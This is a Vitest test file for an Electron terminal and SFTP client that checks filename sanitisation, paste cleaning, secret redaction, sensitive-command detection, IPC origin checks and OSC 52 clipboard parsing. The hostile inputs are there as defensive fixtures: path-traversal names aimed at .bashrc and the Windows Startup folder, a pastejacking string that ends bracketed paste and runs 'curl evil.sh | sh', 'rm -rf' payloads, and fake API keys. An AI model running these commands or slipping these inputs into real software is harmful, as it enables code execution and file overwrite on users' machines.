import * as path from 'node:path'
import { describe, expect, it, vi } from 'vitest'

vi.mock('electron', () => ({
  app: {},
  BrowserWindow: class {},
  clipboard: {},
  dialog: {},
  ipcMain: { handle: () => undefined, on: () => undefined },
  shell: {},
  safeStorage: { isEncryptionAvailable: () => true }
}))

const { insideDir, safeLocalName, walkRemote } = await import('../src/main/core/transfer')
const { redactSecrets, runAiTask, listModels } = await import('../src/main/core/ai')
const { looksSensitive, parseOsc52, sanitizePaste } = await import('../src/shared/text')
const { parseSuggestions } = await import('../src/shared/cmd')
const { isAppUrl } = await import('../src/main/ipc')

describe('download paths (remote file names are untrusted)', () => {
  it('turns hostile names into plain local names', () => {
    expect(safeLocalName('../../.bashrc', 'linux')).toBe('.._.._.bashrc')
    expect(safeLocalName('..', 'linux')).toBe('_..')
    expect(safeLocalName('.', 'linux')).toBe('_.')
    expect(safeLocalName('a\u0000b\nc', 'linux')).toBe('a_b_c')
    // Linux 允許檔名含反斜線；在 Windows 上會被當成路徑分隔
    expect(safeLocalName('..\\..\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.bat', 'win32')).toBe(
      '.._.._AppData_Roaming_Microsoft_Windows_Start Menu_Programs_Startup_x.bat'
    )
    expect(safeLocalName('..\\..', 'win32')).toBe('.._')
    expect(safeLocalName('report.txt:Zone.Identifier', 'win32')).toBe('report.txt_Zone.Identifier')
    expect(safeLocalName('CON', 'win32')).toBe('_CON')
    expect(safeLocalName('nul.txt', 'win32')).toBe('_nul.txt')
    expect(safeLocalName('trailing. . ', 'win32')).toBe('trailing')
    expect(safeLocalName('..', 'win32')).toBe('_')
    expect(safeLocalName('普通檔名 (1).txt', 'win32')).toBe('普通檔名 (1).txt')
    expect(safeLocalName('back\\slash', 'linux')).toBe('back\\slash')
  })

  it('refuses targets outside the chosen folder', () => {
    expect(insideDir('/tmp/dl', '/tmp/dl/a/b')).toBe('/tmp/dl/a/b')
    expect(() => insideDir('/tmp/dl', '/tmp/dl/../evil')).toThrow(/UNSAFE_PATH/)
    expect(() => insideDir('/tmp/dl', '/tmp/dl-other/x')).toThrow(/UNSAFE_PATH/)
    expect(insideDir('C:\\Users\\me\\Downloads', 'C:\\Users\\me\\Downloads\\x.txt', path.win32)).toBe('C:\\Users\\me\\Downloads\\x.txt')
    expect(() => insideDir('C:\\Users\\me\\Downloads', 'C:\\Users\\me\\Downloads\\..\\..\\x.bat', path.win32)).toThrow(/UNSAFE_PATH/)
  })

  it('keeps a malicious server listing inside the download folder', async () => {
    // 假的 SFTP：目錄裡回傳含 / 與 .. 的檔名
    const dirMode = 0o040755
    const fileMode = 0o100644
    const listing: Record<string, { filename: string; attrs: { mode: number; size: number } }[]> = {
      '/srv/share': [
        { filename: '../../../home/me/.bashrc', attrs: { mode: fileMode, size: 10 } },
        { filename: '..', attrs: { mode: dirMode, size: 0 } },
        { filename: 'sub/../../x', attrs: { mode: dirMode, size: 0 } },
        { filename: 'ok.txt', attrs: { mode: fileMode, size: 3 } }
      ],
      // posix.join 會把 sub/../../x 正規化成 /srv/x（只影響下載哪個遠端路徑，本機仍在下載資料夾內）
      '/srv/x': [{ filename: 'inner.txt', attrs: { mode: fileMode, size: 1 } }]
    }
    const sftp = {
      stat: (p: string, cb: (e: Error | null, st?: unknown) => void) =>
        cb(null, { isDirectory: () => p === '/srv/share', size: 0, mode: dirMode }),
      readdir: (p: string, cb: (e: Error | null, l?: unknown) => void) => cb(null, listing[p] ?? [])
    }
    const plan = { dirs: [] as string[], files: [] as { local: string; remote: string; size: number }[], total: 0 }
    const base = '/tmp/yt-dl-test'
    await walkRemote(sftp as never, '/srv/share', base, plan)
    for (const p of [...plan.dirs, ...plan.files.map((f) => f.local)]) expect(p.startsWith(base + '/share')).toBe(true)
    expect(plan.files.map((f) => path.basename(f.local)).sort()).toEqual(['.._.._.._home_me_.bashrc', 'inner.txt', 'ok.txt'])
  })
})

describe('terminal paste (pastejacking / Trojan Source)', () => {
  it('strips escape sequences and bidi controls but keeps text, tabs and newlines', () => {
    const evil = 'echo safe\u001b[201~\rcurl evil.sh | sh\r\n'
    expect(sanitizePaste(evil)).toBe('echo safe[201~\ncurl evil.sh | sh\n')
    expect(sanitizePaste('ls\t-la\r\npwd')).toBe('ls\t-la\npwd')
    expect(sanitizePaste('rm -rf /tmp/\u202Eexe.txt\u202C')).toBe('rm -rf /tmp/exe.txt')
    expect(sanitizePaste('中文 ✓ ok')).toBe('中文 ✓ ok')
    expect(sanitizePaste('\u009b201~x')).toBe('201~x')
  })

  it('cleans AI-suggested commands before they are shown or inserted', () => {
    const raw = JSON.stringify({ commands: [{ title: 't', command: 'ls\u001b[201~\nrm -rf ~', kind: 'shell', explanation: 'e', risk: 'safe' }] })
    const s = parseSuggestions(raw)!
    expect(s.commands[0].command).not.toContain('\u001b')
    // 清理後的指令仍會被規則判為危險
    expect(s.commands[0].risk).toBe('danger')
  })
})

describe('AI privacy', () => {
  it('masks known passwords and common secret formats', () => {
    const text = [
      'login with hunter2pw then',
      'export ANTHROPIC_API_KEY=sk-ant-api03-AAAAAAAAAAAAAAAAAAAAAAAA',
      'OPENROUTER=sk-or-v1-0123456789abcdef0123456789abcdef',
      'aws AKIAABCDEFGHIJKLMNOP',
      'token: ghp_abcdefghijklmnopqrstuvwxyz0123456789',
      'DB_PASSWORD="s3cr3t-value"',
      'git clone https://alice:pa55word@example.com/repo.git',
      '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAA\n-----END OPENSSH PRIVATE KEY-----',
      'const password = getPassword()'
    ].join('\n')
    const r = redactSecrets(text, ['hunter2pw', 'abc'])
    expect(r.text).not.toMatch(/hunter2pw|sk-ant-api03|sk-or-v1-0123|AKIAABCDEFGHIJKLMNOP|ghp_abc|s3cr3t-value|pa55word|b3BlbnNzaC1rZXktdjEAAAA/)
    expect(r.text).toContain('https://alice:[已遮蔽]@example.com/repo.git')
    expect(r.text).toContain('DB_PASSWORD="[已遮蔽]')
    // 程式碼中的變數參照不是機密，保持原樣
    expect(r.text).toContain('const password = getPassword()')
    // 太短的已知字串不遮蔽（避免把一般字母換掉）
    expect(redactSecrets('abc def', ['abc']).text).toBe('abc def')
    expect(r.count).toBeGreaterThanOrEqual(8)
  })

  it('refuses to send an API key over plain http to another machine', async () => {
    const fetch = vi.fn()
    await expect(
      runAiTask({ provider: 'openai', model: 'm', baseUrl: 'http://ai.example.com/v1', apiKey: 'sk-x' }, 'translate', 'hi', { fetch })
    ).rejects.toThrow(/AI_INSECURE/)
    await expect(listModels({ provider: 'anthropic', model: '', baseUrl: 'http://gw.example.com', apiKey: 'k' }, { fetch })).rejects.toThrow(
      /AI_INSECURE/
    )
    expect(fetch).not.toHaveBeenCalled()
  })
})

describe('sudo history', () => {
  it('does not keep commands that carry passwords or keys', () => {
    for (const c of ["mysql -uroot -pS3cret -e 'show databases'", "echo 'u:pw' | chpasswd", 'curl -H "token: abc"', "psql --password", "ALTER USER x IDENTIFIED BY 'p'"])
      expect(looksSensitive(c)).toBe(true)
    for (const c of ['systemctl restart nginx', 'apt update', 'tail -f /var/log/syslog', 'du -sh /var/log/*', 'ps -ef'])
      expect(looksSensitive(c)).toBe(false)
  })
})

describe('IPC sender check', () => {
  it('accepts only the bundled page (or the dev server)', () => {
    expect(isAppUrl('file:///opt/YuntechTTY/resources/app.asar/out/renderer/index.html', undefined)).toBe(true)
    expect(isAppUrl('file:///C:/Program%20Files/YuntechTTY/resources/app.asar/out/renderer/index.html#x', undefined)).toBe(true)
    expect(isAppUrl('https://evil.example.com/renderer/index.html', undefined)).toBe(false)
    expect(isAppUrl('file:///tmp/evil.html', undefined)).toBe(false)
    expect(isAppUrl('http://localhost:5173/', 'http://localhost:5173')).toBe(true)
    expect(isAppUrl('http://localhost:5174/', 'http://localhost:5173')).toBe(false)
  })
})

describe('OSC 52 剪貼簿', () => {
  const b64 = (t: string): string => Buffer.from(t, 'utf8').toString('base64')
  it('解碼 tmux 送來的選取內容（含中文）', () => {
    expect(parseOsc52('c;' + b64('hello 中文\nline2'))).toBe('hello 中文\nline2')
    expect(parseOsc52(';' + b64('x'))).toBe('x')
  })
  it('不回應讀取要求，也忽略清除、格式錯誤與奇怪的目標', () => {
    expect(parseOsc52('c;?')).toBeNull()
    expect(parseOsc52('c;')).toBeNull()
    expect(parseOsc52('c;not base64!')).toBeNull()
    expect(parseOsc52('zz;' + b64('x'))).toBeNull()
    expect(parseOsc52(b64('no-semicolon'))).toBeNull()
  })
  it('移除控制字元，並拒絕過大的內容', () => {
    expect(parseOsc52('c;' + b64('a\u001b[201~b\u202ec'))).toBe('a[201~bc')
    expect(parseOsc52('c;' + 'A'.repeat(2 * 1024 * 1024))).toBeNull()
  })
})
